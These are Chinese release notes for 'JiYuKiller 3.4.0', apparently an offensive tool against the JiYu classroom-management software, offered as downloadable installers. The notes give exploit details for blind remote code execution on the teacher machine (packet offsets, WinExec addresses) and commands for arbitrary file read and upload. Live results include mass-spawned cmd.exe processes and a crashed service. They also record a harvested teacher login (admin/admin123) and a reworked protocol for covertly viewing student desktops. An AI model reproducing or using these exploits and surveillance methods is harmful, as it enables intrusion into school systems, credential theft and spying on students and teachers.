# JiYuKiller 3.4.0（测试版 / Beta）发布说明

> 作者：**Rb9-1376** ｜ 日期：2026-12-18 ｜ 主题：**真机再战** —— 教师端 WinExec 盲打 RCE 与文件读写按实装构建修正复测；屏幕监控按极域真实 UMSP 协议彻底重写，并用 Windows 原生 Media Foundation 解出真学生机 H.264 桌面画面。

## 一、这一版修了什么

| # | 真机现象 | 根因 | 修复 | 复测结果 |
|---|---|---|---|---|
| 1 | 教师端 RCE 偶发不命中 / 与原 PoC 行为不一致 | `TeacherVuln.BuildBlockPacket1440` 先用 `'A'` 填满整包，而真实协议要求 1440 字节分块报文偏移 `0x20`、`0x28` 的两个 DWORD 固定为 **0**；另教师端默认命令 `calc` 在 Win10 上是 UWP 存根，抓不到进程 | 两处 DWORD 写 0；VTable 常量按实装 `TeacherMain.exe`（2.07.0.13488，6,308,640 B）导入表核对：`lstrlenA=0x667310`、`WinExec=0x66731c`（VTable2016=0x667310 正确）；GUI 与 Host 默认命令改为 `cmd`、次数改为 `150` | 学生机→教师机（192.168.110.140）`teacher-vuln … cmd 150`：教师机会话 1 在数秒内出现 **55 个新 `cmd.exe`**（首测 59 个），`TeacherMain` 仍响应；随后经运维通道全部清理 |
| 2 | 屏幕监控没有画面；旧实现只计数不显示 | `JiYuScreenStream.ParseTkpc` 把 TKPC 当成 `[frameId,total,index,codec]` 按片序号重组——与极域真实 UMSP 协议完全不同；且缺少 feature 8 触发帧 | 按真实协议**重写** `JiYuScreenStream`（见第二节）；`JiYuMediaServer` 模拟学生端也改为产出同格式记录（64 B 记录头 HJRF + JPEG，TKPC 分片） | `--prove-screen`：1316 外层包 / 1316 TKPC / 4 记录 / 4 JPEG，产出两张 1024×768 证明图 |
| 3 | 真学生端只推 H.264（HHRF），窗口 `ShowH264` 仅缓存原始流标题显示「请用 VLC/ffplay」 | 无解码器 | 新增 `H264MftDecoder`：纯 P/Invoke 调用 Windows 自带 **Media Foundation H.264 Video Decoder MFT**（IMFTransform vtable），无 ffmpeg、无第三方依赖；`RemoteViewForm.ShowH264` 接入实时解码出图 | 真实抓包 5 条记录 → 解出 2368×1280 桌面帧；`--prove-view` 端到端：送入 5 条记录，解出 1 帧、窗口显示 1 帧并保存 PNG（571,976 B），肉眼确认为真学生机橙色桌面（含 UDENT 水印、jyk 图标、右下 UU 远程通知） |
| 4 | 同机自测时（观看端与目标同一 IP）学生端不理会 feature 8，0 包 | 学生端忽略源 IP == 自身 IP 的观看请求 | `JiYuScreenStream` 的 UDP/TCP 改为按 `LocalIp` 绑定源地址；Host `view` 增加本机 IP 参数；GUI 支持环境变量 `JYK_VIEW_LOCAL_IP` 指定另一源地址；`Dispose` 自动发 feature 13 停止帧 | 使用非学生自身 IP 的源地址后，TCP 4806 订阅立即收到真实记录 |

## 二、真实 UMSP 桌面流协议（本次落地的实现依据）

| 环节 | 格式（小端） |
|---|---|
| 频道端点 | `channel=1` → UDP 端口 `5000 + 1×512 = 5512`；TCP 固定 `4806` |
| 观看触发（教师→学生 UDP 5512） | MESS 包 633 B：`<III>(0x5353454D,1,1)` + 学生 IP 4B + payload 617 B；payload=`<III>(617,8,0x80000000)` + params 604 B + `0x00`。params：@0 RemoteWithVoice=0；@4/@10 本机 IP；@8/@14 u16 本机端口；@36 起 8 个 u32 `1,1,20480,1,1440,25,75,1`（NetworkType/MonitorControlMsg/MaxSendSpeed/RepairMode/MaxPacketSize/FrameLimit/CaptureQuality/TcpCommMode）；@68 学生 IP；@72 `5,12,16` |
| 停止触发 | 同 MESS 头 + payload `<III>(13,0,0)+0x00`（共 29 B） |
| 订阅（教师→学生 TCP 4806） | 20 B hello：`<IIIII>(0x00010000, 0x4F434853 "SHCO", 8, 1, 10)` |
| 外层帧（学生→教师 TCP） | 12 B `<III version=0x10000, magic, payload_len>`；`magic=0x43504B54 "TKPC"`；payload=`u32 channel`（须 ==10）+ 分片 |
| 分片头 | `<III frame_seq, offset(字节偏移), total(整条记录长度)>` + 分片数据；按 seq 重组，`total ≤ 0x241800` |
| 记录 | `<64 B` 为控制记录（如 `SPUC` 光标 16 B）；`≥64 B`：@0 `magic`（`0x46524848 "HHRF"`=H.264 Annex-B / `0x46524A48 "HJRF"`=JPEG / `0x46524D48 "HMRF"`=旧格式）、@4 declared_size、@8 timestamp、@12 encoded_rect 4×i32、@28 visible_rect 4×i32、@44 frame_type，@64 起为载荷（HJRF 从 `FF D8` 起为 JPEG） |

实抓记录样本（`_work/live/umsp-real/recs`）：`rec-0001/0002` 各 64 B（SEI+SPS+PPS）、`rec-0003` 35,863 B（IDR 关键帧，整屏）、`rec-0004` 632 B、`rec-0005` 1,784 B（P 帧增量）。画面编码区 **2368×1280**，即学生机整屏分辨率。

## 三、H.264 解码要点（Media Foundation）

- 枚举 `MFTEnumEx(MFT_CATEGORY_VIDEO_DECODER=…d6c02d4b-6833-45b4-971a-05a4b04bab91)` → 激活 `Microsoft H264 Video Decoder MFT`（IID `IMFTransform=bf94c121-5b05-4e6f-8000-ba598961414d`）。
- 输出类型必须用 `GetOutputAvailableType` 枚举到的现成类型（NV12 1920×1080 等）再 `SetOutputType`；分辨率由解码器在 `STREAM_CHANGE` 后切到 NV12 2368×1280，不能预设 2368×1280。
- 消息用 `0x10000000` BEGIN_STREAMING、`0xE0000000` 或 `SetInputType` 后的 `0x10000003` START_OF_STREAM；样本时间戳须递增。
- **静止画面的坑**：学生机画面不动时只发最初 5 条记录，MFT 会把已解出的帧留在内部缓冲（正常 Feed 永远返回 NEED_MORE_INPUT）。`RemoteViewForm.ShowH264` 在送入后若暂无产出，启动 350 ms 空闲定时器，到点调用 `ProcessMessage(MFT_MESSAGE_COMMAND_DRAIN=1)` 把缓冲帧取出显示，再 `FLUSH(0)` 并把最近一次 SPS/PPS 记为下次重放前缀。
- 已知局限（如实说明）：DRAIN+FLUSH 后解码参考帧丢失，后续只靠 P 帧不会再出图，需等下一个 IDR（学生端刷新关键帧时自动恢复）；连续动画流走正常 Feed 通路不受影响。真机验证范围为初始整屏帧；持续刷新/多关键帧场景受实验条件所限未做长时压测。

## 四、真机实战记录（2026-12-17 ~ 12-18）

| 功能 | 命令 / 入口 | 真机结果 |
|---|---|---|
| 教师端盲打 RCE | `teacher-vuln 192.168.110.140 cmd 150` | 修正后教师会话 1 出现 55 个新 `cmd.exe`，TeacherMain 未崩溃；首测（修正前同参）59 个。已全部清理 |
| 教师端任意文件读取 | `media-down 192.168.110.140 C:\Windows\win.ini` | `[OK] 已存 win.ini (92B)`，内容正确 |
| 教师端任意文件上传 | `media-up 192.168.110.140 C:\Windows\Temp\jykup.txt C:\Windows\Temp\jykup_remote.txt` | 教师端落地文件 39 B 内容一致；**随后 TeacherMain 崩溃**（WER 00:27:37，c0000005 @0x05ab0141），与第三方 PoC README 第 9 行「上传漏洞教师端必然会崩溃一次」一致。已用会话 1 交互式计划任务恢复教师端并用管理员账号登录观察 |
| 教师端凭据勘察 | 读取教师机注册表 / 配置 / 班级模型 | 教师账号存于 `HKLM\SOFTWARE\Wow6432Node\TopDomain\g Class\Teacher\Account1`（256 B UTF-16LE，前 64 wchar 用户名、后 64 wchar 口令）→ `admin / admin123`；`Config.xml` 有 `AutoLogin=1`、`TcpCommPort=4806`、`ChannelId=1` |
| 屏幕监控（UMSP） | `UmspView` 从另一源地址触发 → 抓流 `stream.h264` | 收到外层数据并重组出 5 条记录，H.264 关键帧解出真实学生桌面 |
| 远程屏幕窗口 | `JiYuKiller.App.exe --prove-view <记录目录> <PNG>` | 送入 5 条真实记录 → MFT 解出 1 帧 → `RemoteViewForm` 显示 1 帧（2368×1280），保存 `view-proof.png`（571,976 B），肉眼确认为真学生桌面 |
| UMSP 模拟服务 | `--prove-screen` | 1316 外层包 / 1316 TKPC / 4 记录 / 4 JPEG，JPEG 396,328 B，两张 1024×768 图 |

## 五、测试账本

| 测试集 | 结果 |
|---|---|
| `JiYuKiller.Tests`（主程序） | **102 通过 / 0 失败** |
| `JiYuKiller.App --prove-screen` | 通过（UMSP 新格式 分片→记录→JPEG 全链） |
| `JiYuKiller.App --prove-h264` / `--prove-view` | 通过（真实 H.264 记录 → MFT 解码 → 窗口出图 2368×1280） |
| S 模式即时脚本 `JiYuKiller-Live.ps1` | 本版未改动（仍为 3.3.0 线路；真机实测 GitHub 下载在机房受限，主程序为最终交付主线） |

## 六、获取

- 便携版 x64 / x86：`JiYuKiller-3.4.0-portable-x64.exe`、`JiYuKiller-3.4.0-portable-x86.exe`
- 安装版 x64 / x86：`JiYuKiller-3.4.0-setup-x64.exe`、`JiYuKiller-3.4.0-setup-x86.exe`
- 校验：`SHA256SUMS.txt`
